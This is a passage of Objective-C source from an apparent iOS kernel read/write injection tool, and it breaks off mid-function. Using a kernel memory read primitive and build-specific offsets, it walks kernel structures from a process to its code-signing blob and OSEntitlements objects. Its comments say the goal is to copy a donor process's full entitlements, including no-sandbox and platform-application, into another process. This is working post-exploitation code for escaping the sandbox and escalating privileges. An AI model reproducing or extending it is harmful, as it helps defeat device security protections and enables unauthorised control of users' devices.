#import "hosted_overlay.h"

#import "demo_target.h"
#import "engine_log.h"
#import "engine_mem.h"
#import "engine_process.h"
#import "inject_engine.h"
#import "krw.h"
#import "krw_private.h"
#import "krw_runtime_diag.h"

#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <objc/runtime.h>
#import <stdarg.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <time.h>
#import <unistd.h>

extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);
enum {
    KREHOCSOpsStatus = 0,
    KREHOCSOpsEntitlementsBlob = 7,
    KREHOCSOpsDEREntitlementsBlob = 16,
};

// Offset of proc->p_textvp on iOS 27.2.1 (24B156); matches the 24B156
// lara_offsets table (off_proc_p_textvp = 1336 = 0x538). Fallback scanning
// is used if this candidate does not resolve to a vnode.
static const uint32_t KREHOProcTextVpOffset = 0x538;
static const uint32_t KREHOUbcInfoVnodeOffset = 0x10;
static const uint32_t KREHOUbcInfoCsBlobsOffset = 0x50;
enum {
    KREHOCSBlobReadSize = 0x180,
    KREHOReadOnlySize = 0xF0,
    KREHOEntitlementsObjectSize = 0x28,
    KREHOMaxKernelReadSize = 0x40000,
    KREHOMaxNSDataLength = 0x40000,
    KREHOMaxCSOpsEntitlementsSize = 0x100000,
    KREHOMaxCStringLength = 256,
    KREHOMaxProbeReadCalls = 200000,
    KREHOMaxProbeReadBytes = 8 * 1024 * 1024,
};

// Per-thread probe deadline and read budget. Zero deadline means "not armed"
// (normal reads are unaffected); KREHOSetProbeDeadline() arms it for a probe.
static __thread NSTimeInterval tKREHOProbeDeadline = 0;
static __thread NSUInteger tKREHOProbeReadCalls = 0;
static __thread uint64_t tKREHOProbeReadBytes = 0;
static __thread BOOL tKREHOProbeBudgetExceeded = NO;
static __thread BOOL tKREHOProbeTimedOut = NO;

static NSTimeInterval KREHOMonotonicNow(void) {
    struct timespec ts = {0, 0};
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) {
        return [NSDate timeIntervalSinceReferenceDate];
    }
    return (NSTimeInterval)ts.tv_sec + (NSTimeInterval)ts.tv_nsec / 1e9;
}

static void KREHOSetProbeDeadline(NSTimeInterval seconds) {
    tKREHOProbeDeadline = KREHOMonotonicNow() + seconds;
    tKREHOProbeReadCalls = 0;
    tKREHOProbeReadBytes = 0;
    tKREHOProbeBudgetExceeded = NO;
    tKREHOProbeTimedOut = NO;
}

static void KREHOClearProbeDeadline(void) {
    tKREHOProbeDeadline = 0;
}

static BOOL KREHOProbeDeadlineArmed(void) {
    return tKREHOProbeDeadline != 0;
}

static BOOL KREHOProbeExpired(void) {
    if (tKREHOProbeDeadline != 0 &&
        KREHOMonotonicNow() >= tKREHOProbeDeadline) {
        tKREHOProbeTimedOut = YES;
        return YES;
    }
    return NO;
}

static BOOL KREHOProbeAborted(void) {
    return tKREHOProbeTimedOut || tKREHOProbeBudgetExceeded ||
        KREHOProbeExpired();
}

static BOOL KREHOProbeTimedOut(void) {
    return tKREHOProbeTimedOut;
}

static BOOL KREHOProbeBudgetExceeded(void) {
    return tKREHOProbeBudgetExceeded;
}

static NSString *const KREHOWindowHostingEntitlement =
    @"com.apple.springboard.accessibility-window-hosting";

static uint64_t KREHOReadHexUInt64(NSString *text);

// Entitlements that matter for the C route (TrollSpeed's entitlement set plus
// accessibility/backboard helpers). We only report which of these the donor
// carries; the borrow copies the donor's complete OSEntitlementsReadOnly.
static NSArray<NSString *> *KREHORelevantEntitlementKeys(void) {
    return @[
        @"com.apple.springboard.accessibility-window-hosting",
        @"com.apple.QuartzCore.displayable-context",
        @"com.apple.QuartzCore.secure-mode",
        @"com.apple.backboard.client",
        @"com.apple.private.security.no-sandbox",
        @"platform-application",
        @"com.apple.private.kernel.jetsam",
        @"com.apple.private.memorystatus",
        @"com.apple.private.hid.client.event-dispatch",
    ];
}

static NSArray<NSString *> *KREHostedLogCandidatePaths(void) {
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    // Prefer the directory that already holds krw-engine.log so the owner
    // always finds both files in the same place (important under
    // LiveContainer where NSHomeDirectory() is nested).
    NSString *engineLog = KRELogFilePath();
    NSString *engineDir = engineLog.stringByDeletingLastPathComponent;
    if (engineDir.length) {
        [candidates addObject:
            [engineDir stringByAppendingPathComponent:@"krw-hosted.log"]];
    }
    NSString *documents = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents"];
    NSString *documentsPath =
        [documents stringByAppendingPathComponent:@"krw-hosted.log"];
    if (![candidates containsObject:documentsPath]) {
        [candidates addObject:documentsPath];
    }
    NSString *homePath =
        [NSHomeDirectory() stringByAppendingPathComponent:@"krw-hosted.log"];
    if (![candidates containsObject:homePath]) {
        [candidates addObject:homePath];
    }
    NSString *tmpPath = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"krw-hosted.log"];
    if (![candidates containsObject:tmpPath]) {
        [candidates addObject:tmpPath];
    }
    return candidates;
}

static NSString *KREHostedLogPathInternal(void) {
    static NSString *path;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        for (NSString *candidate in KREHostedLogCandidatePaths()) {
            NSString *directory = candidate.stringByDeletingLastPathComponent;
            if (directory.length) {
                [[NSFileManager defaultManager]
                    createDirectoryAtPath:directory
              withIntermediateDirectories:YES
                               attributes:nil
                                    error:nil];
            }
            int fd = open(candidate.fileSystemRepresentation,
                          O_WRONLY | O_CREAT | O_APPEND, 0644);
            if (fd >= 0) {
                fsync(fd);
                close(fd);
                path = candidate;
                break;
            }
        }
        if (!path) {
            path = KREHostedLogCandidatePaths().firstObject ?:
                [NSTemporaryDirectory()
                    stringByAppendingPathComponent:@"krw-hosted.log"];
        }
    });
    return path;
}

NSString *KREHostedLogPath(void) {
    return KREHostedLogPathInternal();
}

static NSDateFormatter *KREHostedLogFormatter(void) {
    static NSDateFormatter *formatter;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        formatter = [NSDateFormatter new];
        formatter.locale =
            [[NSLocale alloc] initWithLocaleIdentifier:@"en_US_POSIX"];
        formatter.dateFormat = @"yyyy-MM-dd HH:mm:ss.SSS";
    });
    return formatter;
}

static NSLock *KREHostedLogLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        lock = [NSLock new];
    });
    return lock;
}

// Appends exactly one line and fsync()s it before returning. The file is
// opened O_APPEND for every line so a crash or a killed process never leaves
// buffered lines behind. Returns NO with errno/path on any failure instead of
// silently dropping the line.
static BOOL KREHostedAppendLogLineInternal(NSString *taggedLine,
                                           int *outErrno,
                                           NSString **outPath) {
    if (outErrno) *outErrno = 0;
    if (outPath) *outPath = nil;
    if (!taggedLine.length) return YES;
    NSLock *lock = KREHostedLogLock();
    [lock lock];
    BOOL ok = NO;
    int savedErrno = 0;
    NSString *path = KREHostedLogPathInternal();
    @try {
        NSString *stamp =
            [KREHostedLogFormatter() stringFromDate:[NSDate date]];
        NSString *text =
            [NSString stringWithFormat:@"[%@] %@\n", stamp, taggedLine];
        NSData *data = [text dataUsingEncoding:NSUTF8StringEncoding];
        if (!data.length) {
            savedErrno = EINVAL;
        } else {
            int fd = open(path.fileSystemRepresentation,
                          O_WRONLY | O_CREAT | O_APPEND, 0644);
            if (fd < 0) {
                savedErrno = errno;
            } else {
                const uint8_t *bytes = data.bytes;
                size_t remaining = data.length;
                BOOL writeOK = YES;
                while (remaining > 0) {
                    ssize_t written = write(fd, bytes, remaining);
                    if (written < 0) {
                        if (errno == EINTR) continue;
                        savedErrno = errno;
                        writeOK = NO;
                        break;
                    }
                    if (written == 0) {
                        savedErrno = EIO;
                        writeOK = NO;
                        break;
                    }
                    bytes += (size_t)written;
                    remaining -= (size_t)written;
                }
                if (writeOK && fsync(fd) != 0) {
                    savedErrno = errno;
                    writeOK = NO;
                }
                if (close(fd) != 0 && writeOK) {
                    savedErrno = errno;
                    writeOK = NO;
                }
                ok = writeOK;
            }
        }
    } @finally {
        [lock unlock];
    }
    if (outErrno) *outErrno = savedErrno;
    if (outPath) *outPath = path;
    return ok;
}

static BOOL KREHostedAppendLogLine(NSString *taggedLine) {
    int err = 0;
    NSString *path = nil;
    BOOL ok = KREHostedAppendLogLineInternal(taggedLine, &err, &path);
    if (!ok) {
        KRELogFormat(@"[hosted][logfail] path=%@ errno=%d (%s) home=%@",
            path ?: @"?", err, strerror(err), NSHomeDirectory());
    }
    return ok;
}

static void KREHostedAppendLogLineQuiet(NSString *taggedLine) {
    int err = 0;
    NSString *path = nil;
    KREHostedAppendLogLineInternal(taggedLine, &err, &path);
}

static NSString *KREHostedOneLine(NSString *text) {
    if (!text.length) return @"";
    NSString *collapsed =
        [text stringByReplacingOccurrencesOfString:@"\n" withString:@" "];
    collapsed =
        [collapsed stringByReplacingOccurrencesOfString:@"\r" withString:@" "];
    return collapsed;
}

static void KREHostedEmit(KRELogBlock log, NSString *format, ...)
    NS_FORMAT_FUNCTION(2, 3);
static void KREHostedEmit(KRELogBlock log, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (!line.length) return;
    NSString *tagged = [@"[hosted] " stringByAppendingString:line];
    KREHostedAppendLogLine(tagged);
    // Always mirror to krw-engine.log / in-app screen log, even when the
    // dedicated hosted log file could not be written.
    KRELogFormat(@"[hosted] %@", line);
    if (log) log(tagged);
}

static NSString *KREHOHex(uint64_t value) {
    return [NSString stringWithFormat:@"0x%016llx", value];
}

// ---------------------------------------------------------------------------
// Pointer helpers (42-bit kernel VA, MTE/PAC top-byte tolerant)
// ---------------------------------------------------------------------------

typedef struct {
    uint64_t raw;
    uint64_t canonical;
    uint64_t access;
} KREHOPointer;

static BOOL KREHODecodePointer(uint64_t raw, KREHOPointer *out) {
    if (!raw) return NO;
    if ((raw >> 40) == 0xfffffdULL) {
        // 42-bit physical-aperture mapping pointer: keep verbatim.
        if (out) {
            out->raw = raw;
            out->canonical = raw;
            out->access = raw;
        }
        return YES;
    }
    const uint64_t mask = 0x3ffffffffffULL; // 42-bit kernel VA
    const uint64_t tagMask = 0x0f00000000000000ULL;
    uint64_t canonical = raw & mask;
    if (canonical & (UINT64_C(1) << 41)) canonical |= ~mask;
    uint64_t top = canonical >> 32;
    if (canonical == 0 || top < 0xfffffc00ULL || top > 0xfffffeffULL)
        return NO;
    if (out) {
        out->raw = raw;
        out->canonical = canonical;
        out->access = (canonical & ~tagMask) | (raw & tagMask);
    }
    return YES;
}

// Accepts 42-bit kernel logical pointers (tagged or untagged) and the
// 0xfffffd... physical-aperture range, but never user-space pointers.
static BOOL KREHOIsKernelAddress(uint64_t address) {
    if (!address || address == UINT64_MAX) return NO;
    uint64_t normalized = address | 0x0f00000000000000ULL;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL;
}

// Every kernel read goes through this single gate: canonical kernel address,
// no integer overflow across the range, and a hard upper bound on the size.
static BOOL KREHORead(uint64_t address, void *buffer, size_t size) {
    if (!buffer || size == 0 || size > KREHOMaxKernelReadSize) return NO;
    uint64_t end = 0;
    if (!KREHOIsKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KREHOIsKernelAddress(end)) {
        return NO;
    }
    if (KREHOProbeDeadlineArmed()) {
        if (KREHOProbeExpired()) return NO;
        if (tKREHOProbeReadCalls >= (NSUInteger)KREHOMaxProbeReadCalls ||
            (uint64_t)size >
                (uint64_t)KREHOMaxProbeReadBytes - tKREHOProbeReadBytes) {
            tKREHOProbeBudgetExceeded = YES;
            return NO;
        }
        tKREHOProbeReadCalls++;
        tKREHOProbeReadBytes += (uint64_t)size;
    }
    return krw_kreadbuf(address, buffer, size) == KRWStatusOK;
}

static BOOL KREHORead64Raw(uint64_t address, uint64_t *value) {
    if (!value || (address & 7ULL) != 0) return NO;
    return KREHORead(address, value, sizeof(*value));
}

static BOOL KREHOFollowRaw64(uint64_t address, KREHOPointer *out) {
    uint64_t raw = 0;
    if (!KREHORead64Raw(address, &raw)) return NO;
    return KREHODecodePointer(raw, out);
}

static NSString *KREHOReadCString(uint64_t address, size_t maxLength) {
    if (!address || maxLength == 0) return @"";
    if (maxLength > KREHOMaxCStringLength) maxLength = KREHOMaxCStringLength;
    NSMutableData *data = [NSMutableData dataWithLength:maxLength];
    if (!KREHORead(address, data.mutableBytes, maxLength)) return @"";
    const char *bytes = data.bytes;
    size_t length = strnlen(bytes, maxLength);
    if (length == 0) return @"";
    NSString *string = [[NSString alloc] initWithBytes:bytes
                                                length:length
                                              encoding:NSUTF8StringEncoding];
    return string ?: @"";
}

static NSData *KREHOReadData(uint64_t address, size_t length) {
    if (!address || length == 0 || length > KREHOMaxNSDataLength) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:length];
    if (!KREHORead(address, data.mutableBytes, length)) return nil;
    return [data copy];
}

static uint32_t KREHOBe32(const void *bytes) {
    uint32_t value = 0;
    memcpy(&value, bytes, sizeof(value));
    return ntohl(value);
}

static uint64_t KREHOBe64(const void *bytes) {
    uint64_t value = 0;
    memcpy(&value, bytes, sizeof(value));
    return __builtin_bswap64(value);
}

static BOOL KREHODataContainsKey(NSData *data, NSString *key) {
    if (!data.length || !key.length) return NO;
    NSData *needle = [key dataUsingEncoding:NSUTF8StringEncoding];
    return [data rangeOfData:needle options:0 range:NSMakeRange(0, data.length)]
        .location != NSNotFound;
}

// ---------------------------------------------------------------------------
// csops helpers
// ---------------------------------------------------------------------------

static NSString *KREHOCSOPSEntitlementsXML(pid_t pid, int *outRC,
                                           int *outErrno) {
    if (KREHOProbeDeadlineArmed() && KREHOProbeExpired()) return nil;
    size_t capacity = 1 << 16;
    uint8_t *buffer = calloc(1, capacity);
    if (!buffer) return nil;
    errno = 0;
    int rc = csops(pid, KREHOCSOpsEntitlementsBlob, buffer, capacity);
    int savedErrno = errno;
    if (outRC) *outRC = rc;
    if (outErrno) *outErrno = savedErrno;
    NSString *result = nil;
    if (rc != 0) {
        // A too-small buffer returns ERANGE and reports the required size in
        // the first 8 bytes; retry once with that size when it is sane.
        uint32_t needed = KREHOBe32(buffer + 4);
        if (savedErrno == ERANGE && needed > 8 &&
            needed <= (uint32_t)KREHOMaxCSOpsEntitlementsSize) {
            uint8_t *retry = realloc(buffer, needed);
            if (retry) {
                buffer = retry;
                errno = 0;
                rc = csops(pid, KREHOCSOpsEntitlementsBlob, buffer, needed);
                savedErrno = errno;
                if (outRC) *outRC = rc;
                if (outErrno) *outErrno = savedErrno;
                capacity = needed;
            }
        }
    }
    if (rc == 0 && capacity >= 8) {
        uint32_t length = KREHOBe32(buffer + 4);
        if (length > 8 && length <= capacity) {
            result = [[NSString alloc] initWithBytes:buffer + 8
                                              length:length - 8
                                            encoding:NSUTF8StringEncoding] ?:
                @"";
        }
    }
    free(buffer);
    return result;
}

static uint32_t KREHOCSOPSStatusFlags(pid_t pid) {
    uint32_t flags = 0;
    if (csops(pid, KREHOCSOpsStatus, &flags, sizeof(flags)) != 0) return 0;
    return flags;
}

// ---------------------------------------------------------------------------
// Kernel structure resolution: proc -> p_textvp -> vnode -> ubc_info -> cs_blob
// ---------------------------------------------------------------------------

typedef struct {
    KREHOPointer proc;
    KREHOPointer textVp;
    KREHOPointer vnode;
    uint32_t vnodeUbcInfoOffset;
    KREHOPointer ubcInfo;
    uint32_t ubcInfoCsBlobsOffset;
    KREHOPointer csBlob;
} KREHOChain;

static BOOL KREHOResolveVnodeToCSBlob(KREHOPointer vnode, KREHOChain *chain,
                                     KRELogBlock stepLog) {
    uint8_t vnodeBytes[0x220];
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 3/7: read vnode @0x%016llx (0x220 bytes)",
            vnode.access);
    }
    if (!KREHORead(vnode.access, vnodeBytes, sizeof(vnodeBytes))) {
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 3/7: vnode read failed @0x%016llx", vnode.access);
        }
        return NO;
    }
    for (uint32_t off = 0x8; off + 8 <= sizeof(vnodeBytes); off += 8) {
        if (KREHOProbeAborted()) {
            if (stepLog) {
                KREHostedEmit(stepLog,
                    @"step 3/7: aborted at vnode scan (deadline/budget)");
            }
            return NO;
        }
        uint64_t raw = 0;
        memcpy(&raw, vnodeBytes + off, sizeof(raw));
        KREHOPointer ubc;
        if (!KREHODecodePointer(raw, &ubc)) continue;
        uint8_t ubcBytes[0x60];
        if (!KREHORead(ubc.access, ubcBytes, sizeof(ubcBytes))) continue;
        KREHOPointer uiVnode;
        if (!KREHODecodePointer(*(uint64_t *)(ubcBytes + KREHOUbcInfoVnodeOffset),
                                &uiVnode) ||
            uiVnode.canonical != vnode.canonical) continue;
        KREHOPointer csBlob;
        if (!KREHODecodePointer(*(uint64_t *)(ubcBytes + KREHOUbcInfoCsBlobsOffset),
                                &csBlob)) continue;
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 4/7: ubc_info @0x%016llx (vnode+0x%x) verified; reading cs_blob @0x%016llx",
                ubc.access, off, csBlob.access);
        }
        uint8_t blobHead[0x20];
        if (!KREHORead(csBlob.access, blobHead, sizeof(blobHead))) continue;
        KREHOPointer csbVnode;
        if (!KREHODecodePointer(*(uint64_t *)(blobHead + 8), &csbVnode) ||
            csbVnode.canonical != vnode.canonical) continue;
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 5/7: cs_blob @0x%016llx verified (cs_blob+0x08 == vnode)",
                csBlob.canonical);
        }
        chain->vnode = vnode;
        chain->vnodeUbcInfoOffset = off;
        chain->ubcInfo = ubc;
        chain->ubcInfoCsBlobsOffset = KREHOUbcInfoCsBlobsOffset;
        chain->csBlob = csBlob;
        return YES;
    }
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 3/7: no verified vnode->ubc_info->cs_blob chain in 0x220 vnode bytes @0x%016llx",
            vnode.access);
    }
    return NO;
}

static BOOL KREHOResolveProcChain(KREHOPointer proc, KREHOChain *chain,
                                  NSString **error,
                                  KRELogBlock stepLog) {
    memset(chain, 0, sizeof(*chain));
    chain->proc = proc;
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 2/7: read proc->p_textvp @0x%016llx (proc=0x%016llx)",
            proc.access + KREHOProcTextVpOffset, proc.canonical);
    }
    KREHOPointer textVp;
    if (KREHOFollowRaw64(proc.access + KREHOProcTextVpOffset, &textVp) &&
        KREHOResolveVnodeToCSBlob(textVp, chain, stepLog)) {
        chain->textVp = textVp;
        if (stepLog) {
            KREHostedEmit(stepLog, @"step 2/7: p_textvp=0x%016llx",
                          textVp.canonical);
        }
        return YES;
    }
    if (KREHOProbeAborted()) {
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 2/7: aborted before p_textvp fallback (deadline/budget)");
        }
        if (error) *error = @"probe deadline/budget exceeded";
        return NO;
    }
    // Fallback: scan proc fields around the expected p_textvp offset.
    uint8_t procBytes[0x120];
    const uint32_t scanStart = KREHOProcTextVpOffset - 0x40;
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 2/7: p_textvp direct offset 0x%x failed; scanning proc+0x%x (0x%zx bytes)",
            KREHOProcTextVpOffset, scanStart, sizeof(procBytes));
    }
    if (KREHORead(proc.access + scanStart, procBytes, sizeof(procBytes))) {
        for (uint32_t off = 0; off + 8 <= sizeof(procBytes); off += 8) {
            if (KREHOProbeAborted()) {
                if (stepLog) {
                    KREHostedEmit(stepLog,
                        @"step 2/7: aborted in p_textvp fallback scan (deadline/budget)");
                }
                if (error) *error = @"probe deadline/budget exceeded";
                return NO;
            }
            KREHOPointer candidate;
            if (!KREHODecodePointer(*(uint64_t *)(procBytes + off),
                                    &candidate)) continue;
            if (KREHOResolveVnodeToCSBlob(candidate, chain, NULL)) {
                chain->textVp = candidate;
                if (stepLog) {
                    KREHostedEmit(stepLog,
                        @"step 2/7: p_textvp resolved via fallback 0x%x -> 0x%016llx",
                        scanStart + off, candidate.canonical);
                }
                if (error) *error = [NSString stringWithFormat:
                    @"p_textvp resolved via fallback offset 0x%x (expected 0x%x)",
                    scanStart + off, KREHOProcTextVpOffset];
                return YES;
            }
        }
    }
    if (error) *error = @"proc->p_textvp -> vnode -> ubc_info -> cs_blob did not resolve";
    return NO;
}

// ---------------------------------------------------------------------------
// cs_blob + OSEntitlements (H / R) inspection
// ---------------------------------------------------------------------------

typedef struct {
    BOOL valid;
    KREHOPointer H;
    KREHOPointer R;
    uint32_t hReadOnlyFieldOffset;
    uint64_t hReadOnlyRaw;
    uint64_t ownerRaw;
} KREHOSelfEntitlements;

static BOOL KREHOCheckEntitlementsCandidate(KREHOPointer candidate,
                                            KREHOSelfEntitlements *out) {
    uint8_t hBytes[KREHOEntitlementsObjectSize];
    if (!KREHORead(candidate.access, hBytes, sizeof(hBytes))) return NO;
    uint64_t rawR = *(uint64_t *)(hBytes + 0x10);
    KREHOPointer R;
    if (!KREHODecodePointer(rawR, &R)) return NO;
    uint8_t rOwner[8];
    if (!KREHORead(R.access, rOwner, sizeof(rOwner))) return NO;
    uint64_t ownerRaw = *(uint64_t *)rOwner;
    KREHOPointer owner;
    if (!KREHODecodePointer(ownerRaw, &owner) ||
        owner.canonical != candidate.canonical) return NO;
    if (out) {
        memset(out, 0, sizeof(*out));
        out->valid = YES;
        out->H = candidate;
        out->R = R;
        out->hReadOnlyFieldOffset = 0x10;
        out->hReadOnlyRaw = rawR;
        out->ownerRaw = ownerRaw;
    }
    return YES;
}

typedef struct {
    BOOL valid;
    KREHOPointer vnode;
    KREHOPointer csBlob;
    KREHOPointer memKaddr;
    uint32_t memKaddrFieldOffset;
    uint32_t superblobLength;
    uint64_t xmlBlobPtr;
    uint32_t xmlBlobFieldOffset;
    uint64_t derBlobPtr;
    uint32_t derBlobFieldOffset;
    uint64_t cdBlobPtr;
    uint32_t cdBlobFieldOffset;
    uint32_t csbEntitlementsFieldOffset;
    KREHOSelfEntitlements entitlements;
} KREHOCSBlobInfo;

static BOOL KREHORangeFits(uint64_t offset, uint64_t length,
                           NSUInteger total) {
    if (length == 0) return NO;
    if (offset > (uint64_t)total) return NO;
    return length <= (uint64_t)total - offset;
}

static BOOL KREHOInspectCSBlob(KREHOChain *chain, KREHOCSBlobInfo *info,
                               NSData **outSuperblob, NSData **outXML,
                               NSData **outDER, NSString **error,
                               KRELogBlock stepLog) {
    memset(info, 0, sizeof(*info));
    info->csBlob = chain->csBlob;
    info->vnode = chain->vnode;
    if (outSuperblob) *outSuperblob = nil;
    if (outXML) *outXML = nil;
    if (outDER) *outDER = nil;

    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 6/7: read cs_blob @0x%016llx (0x%x bytes)",
            chain->csBlob.access, KREHOCSBlobReadSize);
    }
    if (KREHOProbeAborted()) {
        if (error) *error = @"probe deadline/budget exceeded";
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 6/7: aborted before cs_blob read (deadline/budget)");
        }
        return NO;
    }
    uint8_t blobBytes[KREHOCSBlobReadSize];
    if (!KREHORead(chain->csBlob.access, blobBytes, sizeof(blobBytes))) {
        if (error) *error = @"cs_blob read failed";
        if (stepLog) {
            KREHostedEmit(stepLog, @"step 6/7: cs_blob read failed");
        }
        return NO;
    }

    // 1. Find the code-signature superblob pointer (csb_mem_kaddr).
    for (uint32_t off = 0x18; off + 8 <= sizeof(blobBytes); off += 8) {
        if (KREHOProbeAborted()) {
            if (error) *error = @"probe deadline/budget exceeded";
            return NO;
        }
        uint64_t raw = 0;
        memcpy(&raw, blobBytes + off, sizeof(raw));
        KREHOPointer candidate;
        if (!KREHODecodePointer(raw, &candidate)) continue;
        uint8_t head[8];
        if (!KREHORead(candidate.access, head, sizeof(head))) continue;
        uint32_t magic = KREHOBe32(head);
        uint32_t length = KREHOBe32(head + 4);
        if (magic == 0xfade0cc0 && length >= 12 &&
            length <= (uint32_t)KREHOMaxNSDataLength) {
            info->memKaddr = candidate;
            info->memKaddrFieldOffset = off;
            info->superblobLength = length;
            break;
        }
    }
    if (info->superblobLength == 0) {
        if (error) *error = @"cs_blob superblob pointer not found";
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 6/7: cs_blob superblob pointer not found");
        }
        return NO;
    }
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 6/7: csb_mem_kaddr@+0x%x=0x%016llx superblob_len=%u",
            info->memKaddrFieldOffset, info->memKaddr.canonical,
            info->superblobLength);
    }
    uint64_t memLo = info->memKaddr.canonical;
    uint64_t memHi = 0;
    if (__builtin_add_overflow(memLo, (uint64_t)info->superblobLength,
                               &memHi) ||
        memHi <= memLo) {
        if (error) *error = @"superblob range overflows";
        return NO;
    }

    // 2. Find embedded blob pointers + OSEntitlements object candidate.
    for (uint32_t off = 0x18; off + 8 <= sizeof(blobBytes); off += 8) {
        if (KREHOProbeAborted()) {
            if (error) *error = @"probe deadline/budget exceeded";
            return NO;
        }
        uint64_t raw = 0;
        memcpy(&raw, blobBytes + off, sizeof(raw));
        if (!raw) continue;
        KREHOPointer candidate;
        if (!KREHODecodePointer(raw, &candidate)) continue;
        if (candidate.canonical >= memLo && candidate.canonical < memHi) {
            uint8_t head[8];
            if (!KREHORead(candidate.access, head, sizeof(head))) continue;
            uint32_t magic = KREHOBe32(head);
            if (magic == 0xfade7171) {
                info->xmlBlobPtr = raw;
                info->xmlBlobFieldOffset = off;
                if (stepLog) {
                    KREHostedEmit(stepLog,
                        @"step 6/7: cs_blob+0x%x XML blob @0x%016llx",
                        off, candidate.canonical);
                }
            } else if (magic == 0xfade7172) {
                info->derBlobPtr = raw;
                info->derBlobFieldOffset = off;
                if (stepLog) {
                    KREHostedEmit(stepLog,
                        @"step 6/7: cs_blob+0x%x DER blob @0x%016llx",
                        off, candidate.canonical);
                }
            } else if (magic == 0xfade0c02) {
                info->cdBlobPtr = raw;
                info->cdBlobFieldOffset = off;
            }
            continue;
        }
        if (off < 0x80) continue;
        if (candidate.canonical == chain->csBlob.canonical ||
            candidate.canonical == chain->vnode.canonical) continue;
        KREHOSelfEntitlements ents;
        if (KREHOCheckEntitlementsCandidate(candidate, &ents)) {
            info->entitlements = ents;
            info->csbEntitlementsFieldOffset = off;
            if (stepLog) {
                KREHostedEmit(stepLog,
                    @"step 6/7: OSEntitlements at cs_blob+0x%x H=0x%016llx R=0x%016llx rawR=0x%016llx owner=0x%016llx",
                    off, ents.H.canonical, ents.R.canonical,
                    ents.hReadOnlyRaw, ents.ownerRaw);
            }
        }
    }

    // 3. Read and parse the superblob. Every offset/length pair is checked
    // with overflow-safe arithmetic before any byte is read or any NSRange or
    // NSData is created; count is capped to the index area.
    if (KREHOProbeAborted()) {
        if (error) *error = @"probe deadline/budget exceeded";
        return NO;
    }
    NSData *superblob = KREHOReadData(info->memKaddr.access,
                                      info->superblobLength);
    if (!superblob) {
        if (error) *error = @"superblob read failed";
        if (stepLog) {
            KREHostedEmit(stepLog, @"step 6/7: superblob read failed");
        }
        return NO;
    }
    if (outSuperblob) *outSuperblob = superblob;
    if (superblob.length < 12) {
        if (error) *error = @"superblob shorter than its header";
        return NO;
    }
    const uint8_t *sb = superblob.bytes;
    uint32_t count = KREHOBe32(sb + 8);
    uint64_t maxCount = ((uint64_t)superblob.length - 12ULL) / 8ULL;
    if ((uint64_t)count > maxCount) {
        if (error) {
            *error = [NSString stringWithFormat:
                @"superblob count %u exceeds index capacity %llu (len=%lu)",
                count, maxCount, (unsigned long)superblob.length];
        }
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 6/7: malformed superblob count=%u max=%llu len=%lu",
                count, maxCount, (unsigned long)superblob.length);
        }
        return NO;
    }
    if (stepLog) {
        KREHostedEmit(stepLog,
            @"step 6/7: superblob len=%lu count=%u (validated)",
            (unsigned long)superblob.length, count);
    }
    for (uint32_t i = 0; i < count; ++i) {
        if ((i & 0xFFU) == 0 && KREHOProbeAborted()) {
            if (error) *error = @"probe deadline/budget exceeded";
            if (stepLog) {
                KREHostedEmit(stepLog,
                    @"step 6/7: aborted in superblob parse (deadline/budget)");
            }
            return NO;
        }
        uint64_t indexOffset = 12ULL + (uint64_t)i * 8ULL;
        if (!KREHORangeFits(indexOffset, 8, superblob.length)) break;
        uint32_t type = KREHOBe32(sb + indexOffset);
        uint32_t offset = KREHOBe32(sb + indexOffset + 4);
        if (!KREHORangeFits(offset, 8, superblob.length)) {
            if (stepLog) {
                KREHostedEmit(stepLog,
                    @"step 6/7: superblob[%u] invalid offset=%u (skipped)",
                    i, offset);
            }
            continue;
        }
        uint32_t blobMagic = KREHOBe32(sb + offset);
        uint32_t blobLength = KREHOBe32(sb + offset + 4);
        if (blobLength < 8 ||
            !KREHORangeFits(offset, blobLength, superblob.length)) {
            if (stepLog) {
                KREHostedEmit(stepLog,
                    @"step 6/7: superblob[%u] invalid length=%u offset=%u (skipped)",
                    i, blobLength, offset);
            }
            continue;
        }
        if (stepLog) {
            KREHostedEmit(stepLog,
                @"step 6/7: superblob[%u] type=%u magic=0x%08x offset=%u len=%u",
                i, type, blobMagic, offset, blobLength);
        }
        NSRange payloadRange = NSMakeRange((NSUInteger)offset + 8,
                                           (NSUInteger)blobLength - 8);
        if (type == 5 || blobMagic == 0xfade7171) {
            if (outXML) *outXML = [superblob subdataWithRange:payloadRange];
        } else if (type == 7 || blobMagic == 0xfade7172) {
            if (outDER) *outDER = [superblob subdataWithRange:payloadRange];
        }
    }
    info->valid = YES;
    return YES;
}

// Reads the OSEntitlementsReadOnly object and extracts DER / XML entitlement
// blobs for donor verification and inspection.
static NSDictionary<NSString *, id> *KREHOInspectReadOnly(
    KREHOPointer R, KRELogBlock log, BOOL logDetails) {
    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (KREHOProbeAborted()) {
